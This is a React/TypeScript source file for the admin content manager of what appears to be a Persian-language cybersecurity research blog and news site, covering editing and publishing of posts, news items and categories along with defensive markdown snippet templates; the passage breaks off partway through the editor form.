"use client";

import React, { useState, useEffect } from "react";
import {
  FileText,
  Radio,
  Plus,
  Edit3,
  Trash2,
  Check,
  X,
  Eye,
  Star,
  Flame,
  RotateCcw,
  Save,
  CheckCircle2,
  AlertCircle,
  PlusCircle,
  MinusCircle,
  ExternalLink,
  FolderTree,
  Tag,
  Layers,
  Heading,
  Bold,
  Code,
  Table as TableIcon,
  Quote,
  List,
  ListOrdered,
  Link2,
  Columns,
  SplitSquareVertical,
  AlertTriangle,
  Sparkles,
  Terminal,
} from "lucide-react";
import {
  BlogPost,
  BlogSectionItem,
  NewsArticle,
  NewsSectionItem,
  NewsIoC,
  ContentCategory,
  DEFAULT_CATEGORIES,
  fetchContentStore,
  adminSaveBlogPost,
  adminDeleteBlogPost,
  adminSaveNewsArticle,
  adminDeleteNewsArticle,
  adminSaveCategory,
  adminDeleteCategory,
  adminResetDefaultContent,
  adminUpsertContent,
  reconstructBlogMarkdown,
  reconstructNewsMarkdown,
  UpsertContentPayload,
} from "@/lib/contentStore";
import { MarkdownPreview } from "./MarkdownPreview";

function parseReadTimeMinutes(value: string | number | undefined, fallback = 5) {
  const digits = String(value ?? "").replace(/[۰-۹٠-٩]/g, digit => {
    const code = digit.charCodeAt(0);
    return String(code >= 1776 && code <= 1785 ? code - 1776 : code - 1632);
  });
  const minutes = Number(digits.match(/\d+/)?.[0]);
  return Number.isFinite(minutes) && minutes > 0 ? Math.min(999, minutes) : fallback;
}

function getSubmittedReadTimeMinutes(form: HTMLFormElement, fallback: number) {
  const value = new FormData(form).get("readTimeMinutes");
  return parseReadTimeMinutes(typeof value === "string" ? value : undefined, fallback);
}

function toPersianDigits(value: number) {
  return new Intl.NumberFormat("fa-IR").format(value);
}

interface AdminContentManagerProps {
  onOpenBlogPost?: (slug: string) => void;
  onOpenNewsArticle?: (slug: string) => void;
  portalTheme?: "light" | "dark";
}

export const AdminContentManager: React.FC<AdminContentManagerProps> = ({
  onOpenBlogPost,
  onOpenNewsArticle,
  portalTheme = "light",
}) => {
  const [cmsSubTab, setCmsSubTab] = useState<"blog" | "news" | "categories">("blog");
  const [blogPosts, setBlogPosts] = useState<BlogPost[]>([]);
  const [newsArticles, setNewsArticles] = useState<NewsArticle[]>([]);
  const [categories, setCategories] = useState<ContentCategory[]>(DEFAULT_CATEGORIES);
  const [loading, setLoading] = useState<boolean>(true);
  const [saving, setSaving] = useState<boolean>(false);
  const [feedback, setFeedback] = useState<{ type: "success" | "error"; text: string } | null>(
    null
  );

  // Editor state
  const [editingBlog, setEditingBlog] = useState<BlogPost | null>(null);
  const [editingNews, setEditingNews] = useState<NewsArticle | null>(null);
  const [editingCategory, setEditingCategory] = useState<ContentCategory | null>(null);
  const [isNewCategoryModal, setIsNewCategoryModal] = useState<boolean>(false);
  const [editorViewMode, setEditorViewMode] = useState<"split" | "edit" | "preview">("split");

  useEffect(() => {
    let cancelled = false;
    fetchContentStore().then((res) => {
      if (!cancelled) {
        setBlogPosts(res.blogPosts || []);
        setNewsArticles(res.newsArticles || []);
        if (res.categories && res.categories.length > 0) {
          setCategories(res.categories);
        }
        setLoading(false);
      }
    });
    return () => {
      cancelled = true;
    };
  }, []);

  const showToast = (type: "success" | "error", text: string) => {
    setFeedback({ type, text });
    setTimeout(() => setFeedback(null), 4000);
  };

  // ============================================================================
  // CATEGORIES CRUD HANDLERS
  // ============================================================================
  const handleStartNewCategory = () => {
    setEditingCategory({
      id: `cat-${Date.now()}`,
      name: "",
      slug: "",
      description: "",
      targetType: "all",
    });
    setIsNewCategoryModal(true);
  };

  const handleSaveCategory = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!editingCategory || !editingCategory.name.trim()) {
      showToast("error", "لطفاً نام دسته‌بندی را وارد نمایید.");
      return;
    }

    setSaving(true);
    try {
      const slug =
        editingCategory.slug.trim() ||
        editingCategory.name
          .trim()
          .toLowerCase()
          .replace(/\s+/g, "-")
          .replace(/[^a-z0-9-]/g, "") ||
        `cat-${Date.now().toString().slice(-4)}`;

      const cleanCat: ContentCategory = {
        ...editingCategory,
        slug,
        targetType: editingCategory.targetType || "all",
      };

      const res = await adminSaveCategory(cleanCat);
      if (res.ok) {
        setCategories(res.categories);
        setEditingCategory(null);
        setIsNewCategoryModal(false);
        showToast("success", res.message || "دسته‌بندی با موفقیت ذخیره شد.");
      } else {
        showToast("error", res.error || "خطا در ذخیره دسته‌بندی.");
      }
    } catch {
      showToast("error", "خطای شبکه هنگام ارتباط با سرور.");
    } finally {
      setSaving(false);
    }
  };

  const handleDeleteCategory = async (catId: string) => {
    if (!confirm("آیا از حذف این دسته‌بندی اطمینان دارید؟")) return;
    setSaving(true);
    try {
      const res = await adminDeleteCategory(catId);
      if (!res.ok) { showToast("error", res.message); return; }
      setCategories(res.categories);
      showToast("success", "دسته‌بندی با موفقیت حذف شد.");
    } catch {
      showToast("error", "خطا در حذف دسته‌بندی.");
    } finally {
      setSaving(false);
    }
  };

  // ============================================================================
  // MARKDOWN TOOLBAR HELPER
  // ============================================================================
  const insertMarkdownSnippet = (
    type: "h2" | "h3" | "bold" | "code_inline" | "code_block" | "table" | "callout" | "bullet" | "numbered" | "link",
    target: "blog" | "news"
  ) => {
    let snippet = "";
    switch (type) {
      case "h2":
        snippet = "\n## عنوان بخش جدید تحلیلی\n";
        break;
      case "h3":
        snippet = "\n### زیرعنوان فنی بخش\n";
        break;
      case "bold":
        snippet = "**متن پررنگ**";
        break;
      case "code_inline":
        snippet = "`دستور یا نام متغیر`";
        break;
      case "code_block":
        snippet = "\n```powershell\n# کوئری پایش یا اسکریپت تحلیل\nGet-Process | Where-Object { $_.Path -like \"*AppData*\" }\n```\n";
        break;
      case "table":
        snippet = "\n| شاخص / مولفه | مقدار | وضعیت / تحلیل |\n|---|---|---|\n| C2 Server | 198.51.100.45:443 | فعال در پویش‌ها |\n| User-Agent | Mozilla/5.0 ... | مشکوک |\n";
        break;
      case "callout":
        snippet = "\n> ⚠️ **هشدار امنیتی:** بررسی مداوم پردازه‌های مورد اعتماد مرورگر و جلوگیری از تزریق DLL الزامی است.\n";
        break;
      case "bullet":
        snippet = "\n- اقدام دفاعی اول\n- اقدام دفاعی دوم\n- اقدام دفاعی سوم\n";
        break;
      case "numbered":
        snippet = "\n1. گام اول: جداسازی هاست از شبکه\n2. گام دوم: جمع‌آوری دامپ حافظه\n3. گام سوم: تحلیل ترافیک DNS\n";
        break;
      case "link":
        snippet = "[عنوان منبع تحلیل](https://roham.cyber/research)";
        break;
    }

    if (target === "blog" && editingBlog) {
      const current = editingBlog.bodyMarkdown || "";
      setEditingBlog({
        ...editingBlog,
        bodyMarkdown: current + snippet,
      });
    } else if (target === "news" && editingNews) {
      const current = editingNews.bodyMarkdown || "";
      setEditingNews({
        ...editingNews,
        bodyMarkdown: current + snippet,
      });
    }
  };

  // ============================================================================
  // BLOG CRUD HANDLERS (v2 Markdown & upsert_content)
  // ============================================================================
  const handleStartNewBlog = () => {
    setEditingBlog({
      id: `new-${crypto.randomUUID()}`, slug: `article-${crypto.randomUUID()}`,
      title: "", subtitle: "", summary: "", category: "گزارش‌های فنی و رایت‌آپ", categoryId: "writeups-research",
      readTime: "۱ دقیقه", readTimeMinutes: 1, date: "", author: "تیم پژوهش رهام", authorRole: "Roham Cyber Defense Lab",
      difficulty: "متوسط", keywords: [], tags: [], status: "draft", isFeatured: false, views: 0,
      bodyMarkdown: "", tldr: [], takeaways: [], references: [],
      content: { intro: "", sections: [], conclusion: "", actionableTakeaways: [] },
    });
    setEditorViewMode("split");
  };

  const handleOpenEditBlog = (post: BlogPost) => {
    const bodyMarkdown = reconstructBlogMarkdown(post);
    setEditingBlog({
      ...post,
      bodyMarkdown,
      tags: post.tags || post.keywords || [],
      keywords: post.keywords || post.tags || [],
      takeaways: post.takeaways || post.content?.actionableTakeaways || [],
    });
    setEditorViewMode("split");
  };

  const handleSaveBlog = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();
    if (!editingBlog) return;
    if (!editingBlog.title.trim() || !editingBlog.summary.trim()) {
      showToast("error", "لطفاً عنوان و خلاصه مقاله را وارد نمایید.");
      return;
    }
    if (!editingBlog.bodyMarkdown || !editingBlog.bodyMarkdown.trim()) {
      showToast("error", "لطفاً متن اصلی مقاله (Markdown) را وارد نمایید.");
      return;
    }

    setSaving(true);
    const readTimeMinutes = getSubmittedReadTimeMinutes(e.currentTarget, 8);
    const selectedCat = categories.find((c) => c.name === editingBlog.category || c.slug === editingBlog.categoryId);
    const categoryId = selectedCat?.slug || editingBlog.categoryId || "malware-infostealers";
    const slug = editingBlog.slug.trim() || `article-${Date.now().toString().slice(-6)}`;

    const payload: UpsertContentPayload = {
      action: "upsert_content",
      type: "blog",
      content: {
        slug,
        title: editingBlog.title.trim(),
        subtitle: editingBlog.subtitle?.trim() || "",
        summary: editingBlog.summary.trim(),
        categoryId,
        tags: (editingBlog.tags || editingBlog.keywords || []).map((t) => t.trim()).filter(Boolean),
        status: editingBlog.status,
        publishedAt: editingBlog.publishedAt || new Date().toISOString(),
        author: {
          name: editingBlog.author || "تیم پژوهش امنیت سایبری رهام",
          role: editingBlog.authorRole || "Roham Threat Research Labs",
        },
        difficulty: editingBlog.difficulty || "تخصصی (Deep-Dive)",
        readTimeMinutes,
        isFeatured: !!editingBlog.isFeatured,
        tldr: (editingBlog.tldr || []).map((t) => t.trim()).filter(Boolean),
        takeaways: (editingBlog.takeaways || editingBlog.content?.actionableTakeaways || []).map((t) => t.trim()).filter(Boolean),
        references: editingBlog.references || [],
        bodyMarkdown: editingBlog.bodyMarkdown.trim(),
      },
    };

    const res = await adminUpsertContent(payload);
    setSaving(false);
    if (res.ok) {
      const savedPost = (res.data as { payload?: BlogPost } | undefined)?.payload;
      if (savedPost) {
        setBlogPosts((current) => current.some((post) => post.id === savedPost.id)
          ? current.map((post) => post.id === savedPost.id ? savedPost : post)
          : [savedPost, ...current]);
      } else if (res.blogPosts) {
        setBlogPosts(res.blogPosts);
      }
      setEditingBlog(null);
      showToast("success", `${res.message || "مقاله وبلاگ ذخیره شد."} زمان مطالعه: ${toPersianDigits(readTimeMinutes)} دقیقه.`);
    } else {
      showToast("error", res.error || "خطا در ذخیره مقاله");
    }
  };

  const handleDeleteBlog = async (id: string) => {
    const res = await adminDeleteBlogPost(id);
    if (res.ok) {
      if (res.blogPosts) setBlogPosts(res.blogPosts);
      showToast("success", "مقاله وبلاگ با موفقیت حذف شد.");
    } else { showToast("error", res.message); }
  };

  const handleToggleBlogStatus = async (post: BlogPost) => {
    const updated: BlogPost = {
      ...post,
      status: post.status === "published" ? "draft" : "published",
    };
    const res = await adminSaveBlogPost(updated);
    if (res.ok) {
      if (res.blogPosts) setBlogPosts(res.blogPosts);
      showToast(
        "success",
        updated.status === "published"
          ? "مقاله در وبلاگ عمومی منتشر شد."
          : "مقاله به حالت پیش‌نویس تغییر یافت."
      );
    } else { showToast("error", res.message); }
  };

  // ============================================================================
  // NEWS CRUD HANDLERS (v2 Markdown & upsert_content)
  // ============================================================================
  const handleStartNewNews = () => {
    setEditingNews({
      id: `new-${crypto.randomUUID()}`, slug: `news-${crypto.randomUUID()}`,
      title: "", subtitle: "", summary: "", category: "security-alerts", categoryLabel: "اخبار امنیت", categoryId: "security-alerts",
      severity: "INFO", status: "draft", isBreaking: false, date: "", readTime: "۱ دقیقه", readTimeMinutes: 1,
      author: "تحریریه رهام", source: "", views: 0, keywords: [], tags: [], bodyMarkdown: "", keyHighlights: [], iocs: [], sections: [],
    });
    setEditorViewMode("split");
  };

  const handleOpenEditNews = (article: NewsArticle) => {
    const bodyMarkdown = reconstructNewsMarkdown(article);
    setEditingNews({
      ...article,
      bodyMarkdown,
      tags: article.tags || article.keywords || [],
      keywords: article.keywords || article.tags || [],
    });
    setEditorViewMode("split");
  };

  const handleSaveNews = async (e: React.FormEvent<HTMLFormElement>) => {
    e.preventDefault();
    if (!editingNews) return;
    if (!editingNews.title.trim() || !editingNews.summary.trim()) {
      showToast("error", "لطفاً عنوان و خلاصه گزارش خبری را وارد نمایید.");
      return;
    }
    if (!editingNews.bodyMarkdown || !editingNews.bodyMarkdown.trim()) {
      showToast("error", "لطفاً متن اصلی خبر (Markdown) را وارد نمایید.");
      return;
    }

    setSaving(true);
    const readTimeMinutes = getSubmittedReadTimeMinutes(e.currentTarget, 5);
    const selectedCat = categories.find((c) => c.name === editingNews.category || c.slug === editingNews.categoryId);
    const categoryId = selectedCat?.slug || editingNews.categoryId || "security-alerts";
    const slug = editingNews.slug.trim() || `news-${Date.now().toString().slice(-6)}`;

    const payload: UpsertContentPayload = {
      action: "upsert_content",
      type: "news",
      content: {
        slug,
        title: editingNews.title.trim(),
        subtitle: editingNews.subtitle?.trim() || "",
        summary: editingNews.summary.trim(),
        categoryId,
        tags: (editingNews.tags || editingNews.keywords || []).map((t) => t.trim()).filter(Boolean),
        severity: (editingNews.severity?.toLowerCase() as any) || "critical",
        isBreaking: !!editingNews.isBreaking,
        status: editingNews.status,
        publishedAt: editingNews.publishedAt || new Date().toISOString(),
        readTimeMinutes,
        source: {
          name: editingNews.source || "Roham Threat Intel / CERT",
          url: editingNews.sourceUrl || "",
        },
        tldr: (editingNews.keyHighlights || []).map((t) => t.trim()).filter(Boolean),
        iocs: (editingNews.iocs || []).filter((i) => i.value.trim() !== ""),
        bodyMarkdown: editingNews.bodyMarkdown.trim(),
      },
    };

    const res = await adminUpsertContent(payload);
    setSaving(false);
    if (res.ok) {
      const savedArticle = (res.data as { payload?: NewsArticle } | undefined)?.payload;
      if (savedArticle) {
        setNewsArticles((current) => current.some((article) => article.id === savedArticle.id)
          ? current.map((article) => article.id === savedArticle.id ? savedArticle : article)
          : [savedArticle, ...current]);
      } else if (res.newsArticles) {
        setNewsArticles(res.newsArticles);
      }
      setEditingNews(null);
      showToast("success", `${res.message || "گزارش خبری ذخیره شد."} زمان مطالعه: ${toPersianDigits(readTimeMinutes)} دقیقه.`);
    } else {
      showToast("error", res.error || "خطا در ذخیره خبر");
    }
  };

  const handleDeleteNews = async (id: string) => {
    const res = await adminDeleteNewsArticle(id);
    if (res.ok) {
      if (res.newsArticles) setNewsArticles(res.newsArticles);
      showToast("success", "گزارش خبری از رادار حذف شد.");
    } else { showToast("error", res.message); }
  };

  const handleToggleNewsStatus = async (article: NewsArticle) => {
    const updated: NewsArticle = {
      ...article,
      status: article.status === "published" ? "draft" : "published",
    };
    const res = await adminSaveNewsArticle(updated);
    if (res.ok) {
      if (res.newsArticles) setNewsArticles(res.newsArticles);
      showToast(
        "success",
        updated.status === "published"
          ? "خبر امنیتی در رادار منتشر شد."
          : "خبر به حالت پیش‌نویس تغییر یافت."
      );
    } else { showToast("error", res.message); }
  };

  const handleResetAllDefaults = async () => {
    const res = await adminResetDefaultContent();
    if (!res.ok) { showToast("error", res.message); return; }
    setBlogPosts(res.blogPosts);
    setNewsArticles(res.newsArticles);
    showToast("success", res.message);
  };

  // ============================================================================
  // RENDER: BLOG POST EDITOR FORM (v2 Markdown & Live Preview)
  // ============================================================================
  if (editingBlog) {
    const blogMarkdownText = editingBlog.bodyMarkdown || "";
    const blogWordCount = blogMarkdownText.trim() ? blogMarkdownText.trim().split(/\s+/).length : 0;
    const blogCharCount = blogMarkdownText.length;
    const blogEstimatedMinutes = Math.max(1, Math.ceil(blogWordCount / 180));

    return (
      <div className="rounded-2xl admin-surface border admin-border p-6 space-y-6">
        {/* Editor Top Bar */}
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 border-b admin-border pb-4">
          <div className="space-y-1">
            <div className="flex items-center gap-2.5">
              <FileText className="w-5 h-5 admin-accent" />
              <h2 className="text-base font-extrabold admin-ink">
                ویرایش مقاله
              </h2>
              <span className="px-2 py-0.5 rounded-full admin-accent-soft admin-accent font-mono text-[10px] font-bold border admin-accent-border">
                پیش‌نمایش زنده
              </span>
            </div>
            <p className="text-xs admin-muted">
              متن را ویرایش کنید، پیش‌نمایش را ببینید و وضعیت انتشار را انتخاب کنید.
            </p>
          </div>

          <div className="flex items-center gap-2">
            {/* View Mode Switcher */}
            <div className="flex items-center p-1 rounded-xl admin-canvas border admin-border text-xs">
              <button
                type="button"
                onClick={() => setEditorViewMode("split")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "split"
                    ? "admin-primary admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="نمای همزمان ادیتور و پیش‌نمایش"
              >
                <Columns className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">نمای دوگانه</span>
              </button>
              <button
                type="button"
                onClick={() => setEditorViewMode("edit")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "edit"
                    ? "admin-primary admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="فقط ویرایشگر متنی"
              >
                <Edit3 className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">ویرایشگر</span>
              </button>
              <button
                type="button"
                onClick={() => setEditorViewMode("preview")}
                className={`flex items-center gap-1.5 px-3 py-1.5 rounded-lg font-bold transition-colors cursor-pointer ${
                  editorViewMode === "preview"
                    ? "admin-primary admin-ink shadow-sm"
                    : "admin-muted hover:admin-ink"
                }`}
                title="فقط پیش‌نمایش زنده"
              >
                <Eye className="w-3.5 h-3.5" />
                <span className="hidden sm:inline">پیش‌نمایش</span>
              </button>
            </div>

            <button
              onClick={() => setEditingBlog(null)}
              className="flex items-center gap-1.5 px-3 py-2 rounded-xl admin-soft hover:admin-soft admin-muted text-xs font-bold cursor-pointer"
            >
              <X className="w-4 h-4" />
              <span>انصراف</span>
            </button>
          </div>
        </div>

        <form onSubmit={handleSaveBlog} className="space-y-6 text-xs">
          {/* Metadata Card */}
          <div className="rounded-2xl admin-canvas border admin-border p-5 space-y-4">
            <div className="flex items-center justify-between border-b admin-border pb-3">
              <span className="text-xs font-extrabold admin-ink flex items-center gap-2">
                <Tag className="w-4 h-4 admin-accent" />
                <span>شناسنامه و متادیتای مقاله</span>
              </span>
              <span className="text-[11px] admin-muted font-mono">
                slug: /{editingBlog.slug || "..."}
              </span>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
              <div className="md:col-span-2 space-y-1.5">
                <label className="font-bold admin-muted block">عنوان اصلی مقاله *</label>
                <input
                  type="text"
                  required
                  value={editingBlog.title}
                  onChange={(e) => setEditingBlog({ ...editingBlog, title: e.target.value })}
                  placeholder="مثال: کالبدشکافی عمیق روش‌های نوین بایپس App-Bound Encryption..."
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink font-bold focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">دسته‌بندی تخصصی *</label>
                <select
                  value={editingBlog.category}
                  onChange={(e) => {
                    const selCat = categories.find((c) => c.name === e.target.value);
                    setEditingBlog({
                      ...editingBlog,
                      category: e.target.value,
                      categoryId: selCat?.slug || editingBlog.categoryId,
                    });
                  }}
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                >
                  {categories
                    .filter((c) => c.targetType === "all" || c.targetType === "blog")
                    .map((c) => (
                      <option key={c.id} value={c.name}>
                        {c.name}
                      </option>
                    ))}
                </select>
              </div>

              <div className="md:col-span-2 space-y-1.5">
                <label className="font-bold admin-muted block">زیرعنوان تحلیلی (Subtitle)</label>
                <input
                  type="text"
                  value={editingBlog.subtitle || ""}
                  onChange={(e) => setEditingBlog({ ...editingBlog, subtitle: e.target.value })}
                  placeholder="چگونه توسعه‌دهندگان بدافزار مکانیزم جدید کروم را دور می‌زنند؟"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">سطح دشواری فنی</label>
                <select
                  value={editingBlog.difficulty}
                  onChange={(e) =>
                    setEditingBlog({
                      ...editingBlog,
                      difficulty: e.target.value as BlogPost["difficulty"],
                    })
                  }
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                >
                  <option value="مقدماتی">مقدماتی</option>
                  <option value="متوسط">متوسط</option>
                  <option value="پیشرفته">پیشرفته</option>
                  <option value="تخصصی (Deep-Dive)">تخصصی (Deep-Dive)</option>
                </select>
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">نامک آدرس مستقیم (URL Slug)</label>
                <input
                  type="text"
                  value={editingBlog.slug}
                  onChange={(e) => setEditingBlog({ ...editingBlog, slug: e.target.value })}
                  dir="ltr"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-accent font-mono text-left focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">نویسنده / پژوهشگاه</label>
                <input
                  type="text"
                  value={editingBlog.author}
                  onChange={(e) => setEditingBlog({ ...editingBlog, author: e.target.value })}
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">زمان تخمینی مطالعه (دقیقه)</label>
                <input
                  type="number"
                  name="readTimeMinutes"
                  min={1}
                  max={999}
                  required
                  dir="ltr"
                  value={editingBlog.readTimeMinutes ?? parseReadTimeMinutes(editingBlog.readTime, 8)}
                  onChange={(e) => {
                    const raw = e.target.value;
                    const minutes = raw ? Math.min(999, Math.max(1, Number(raw))) : undefined;
                    setEditingBlog({ ...editingBlog, readTime: minutes ? `${minutes} دقیقه` : "", readTimeMinutes: minutes });
                  }}
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="md:col-span-3 space-y-1.5">
                <label className="font-bold admin-muted block">
                  تگ‌ها و کلیدواژه‌ها (جداشده با کاما انگلیسی ,)
                </label>
                <input
                  type="text"
                  value={(editingBlog.tags || editingBlog.keywords || []).join(", ")}
                  onChange={(e) => {
                    const items = e.target.value.split(",").map((s) => s.trim()).filter(Boolean);
                    setEditingBlog({
                      ...editingBlog,
                      tags: items,
                      keywords: items,
                    });
                  }}
                  dir="ltr"
                  placeholder="AppBoundEncryption, Chromium, Infostealer, DPAPI"
                  className="w-full admin-surface border admin-border rounded-xl px-3.5 py-2.5 admin-accent font-mono text-left focus:admin-accent-border focus:outline-none"
                />
              </div>
            </div>

            {/* Status & Featured Toggles */}
            <div className="flex flex-wrap items-center gap-6 pt-3 border-t admin-border">
              <label className="flex items-center gap-2 cursor-pointer">
                <input
                  type="checkbox"
                  checked={editingBlog.status === "published"}
                  onChange={(e) =>
                    setEditingBlog({
                      ...editingBlog,
                      status: e.target.checked ? "published" : "draft",
                    })
                  }
                  className="w-4 h-4 accent-emerald-500 rounded"
                />
                <span className="font-bold admin-ink">
                  انتشار عمومی فوری در وبلاگ (Published)
                </span>
              </label>

              <label className="flex items-center gap-2 cursor-pointer">
                <input
                  type="checkbox"
                  checked={editingBlog.isFeatured}
                  onChange={(e) =>
                    setEditingBlog({ ...editingBlog, isFeatured: e.target.checked })
                  }
                  className="w-4 h-4 accent-amber-500 rounded"
                />
                <span className="font-bold text-amber-300 flex items-center gap-1">
                  <Star className="w-3.5 h-3.5 text-amber-400" />
                  <span>نمایش در باکس ویژه سرخط (Featured Spotlight)</span>
                </span>
              </label>
            </div>

            {/* Summary & TL;DR Grid */}
            <div className="grid grid-cols-1 md:grid-cols-2 gap-4 pt-2">
              <div className="space-y-1.5">
                <label className="font-bold admin-muted block">
                  چکیده کوتاه مقاله (نمایش در کارت‌های وبلاگ) *
                </label>
                <textarea
                  rows={3}
                  required
                  value={editingBlog.summary}
                  onChange={(e) => setEditingBlog({ ...editingBlog, summary: e.target.value })}
                  placeholder="خلاصه دو یا سه جمله‌ای برای معرفی مقاله در لیست مقالات..."
                  className="w-full admin-surface border admin-border rounded-xl p-3 admin-ink leading-relaxed focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="space-y-1.5">
                <label className="font-bold admin-accent block">
                  خلاصه مدیریتی (TL;DR — هر خط یک نکته کلیدی)
                </label>
                <textarea
                  rows={3}
                  value={(editingBlog.tldr || []).join("\n")}
                  onChange={(e) =>
                    setEditingBlog({ ...editingBlog, tldr: e.target.value.split("\n") })
                  }
                  placeholder="تکنیک‌های قدیمی DPAPI منسوخ شده‌اند.&#10;استیلرها با تزریق کد کلید را از حافظه استخراج می‌کنند."
                  className="w-full admin-surface border admin-border rounded-xl p-3 admin-ink leading-relaxed focus:admin-accent-border focus:outline-none"
                />
              </div>

              <div className="md:col-span-2 space-y-1.5">
                <label className="font-bold admin-accent block">
                  چک‌لیست دفاعی و اقدامات کلیدی (Takeaways — هر خط یک مورد)
                </label>
                <textarea
                  rows={2}
                  value={(editingBlog.takeaways || editingBlog.content?.actionableTakeaways || []).join("\n")}
                  onChange={(e) =>
                    setEditingBlog({
                      ...editingBlog,
                      takeaways: e.target.value.split("\n"),
                      content: {
                        ...editingBlog.content,
                        actionableTakeaways: e.target.value.split("\n"),
                      },
                    })
                  }
                  placeholder="محدودسازی دسترسی به دایرکتوری User Data مرورگر&#10;کوتاه کردن طول عمر کوکی‌ها و پیاده‌سازی DPoP"
                  className="w-full admin-surface border admin-border rounded-xl p-3 admin-ink leading-relaxed focus:admin-accent-border focus:outline-none"
                />
              </div>
            </div>
          </div>

          {/* Core Markdown Workspace Container */}
          <div className="space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex items-center gap-2">
                <span className="text-sm font-extrabold admin-ink">
                  بدنه اصلی مقاله (Markdown Body)
                </span>
                <span className="text-[11px] font-mono admin-muted">
                  {blogWordCount} کلمه · {blogCharCount} کاراکتر · مطالعه حدود {blogEstimatedMinutes} دقیقه
                </span>
              </div>

              {/* Fast Markdown Toolbar */}
              <div className="flex flex-wrap items-center gap-1.5 admin-canvas p-1.5 rounded-xl border admin-border text-xs">
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("h2", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="تیتر سطح ۲"
                >
                  ## تیتر ۲
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("h3", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="تیتر سطح ۳"
                >
                  ### تیتر ۳
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("bold", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted font-bold cursor-pointer"
                  title="متن ضخیم"
                >
                  Bold
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("code_inline", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent font-mono text-[11px] cursor-pointer"
                  title="کد درون‌خطی"
                >
                  `Code`
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("code_block", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent font-mono text-[11px] flex items-center gap-1 cursor-pointer"
                  title="بلاک کد اسکریپت"
                >
                  <Terminal className="w-3 h-3" />
                  <span>```Code</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("table", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted flex items-center gap-1 cursor-pointer"
                  title="جدول داده"
                >
                  <TableIcon className="w-3 h-3" />
                  <span>جدول</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("callout", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft text-amber-400 flex items-center gap-1 cursor-pointer"
                  title="کال‌اوت و هشدار امنیتی"
                >
                  <AlertTriangle className="w-3 h-3" />
                  <span>هشدار</span>
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("bullet", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted cursor-pointer"
                  title="لیست گلوله‌ای"
                >
                  • لیست
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("numbered", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-muted cursor-pointer"
                  title="لیست شماره‌دار"
                >
                  ۱. شماره‌دار
                </button>
                <button
                  type="button"
                  onClick={() => insertMarkdownSnippet("link", "blog")}
                  className="px-2 py-1 rounded admin-surface hover:admin-soft admin-accent flex items-center gap-1 cursor-pointer"
                  title="پیوند و لینک"
                >
                  <Link2 className="w-3 h-3" />
                  <span>لینک</span>
                </button>
              </div>
            </div>

            {/* View Mode Layout */}
            {editorViewMode === "split" && (
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
                <div className="space-y-1.5 flex flex-col">
                  <div className="flex items-center justify-between text-[11px] admin-muted font-mono px-1">
                    <span>ویرایشگر Markdown (RTL / Mono)</span>
                    <span>خطوط باز و فاصله‌گذاری استاندارد</span>
                  </div>
                  <textarea
                    rows={22}
                    required
                    value={editingBlog.bodyMarkdown || ""}
                    onChange={(e) =>
                      setEditingBlog({ ...editingBlog, bodyMarkdown: e.target.value })
                    }
                    placeholder="## ۱. بررسی معماری حفاظتی&#10;&#10;متن فنی مقاله را به صورت Markdown وارد نمایید...&#10;&#10;```powershell&#10;Get-Process&#10;```&#10;&#10;> ⚠️ هشدار امنیتی: ..."
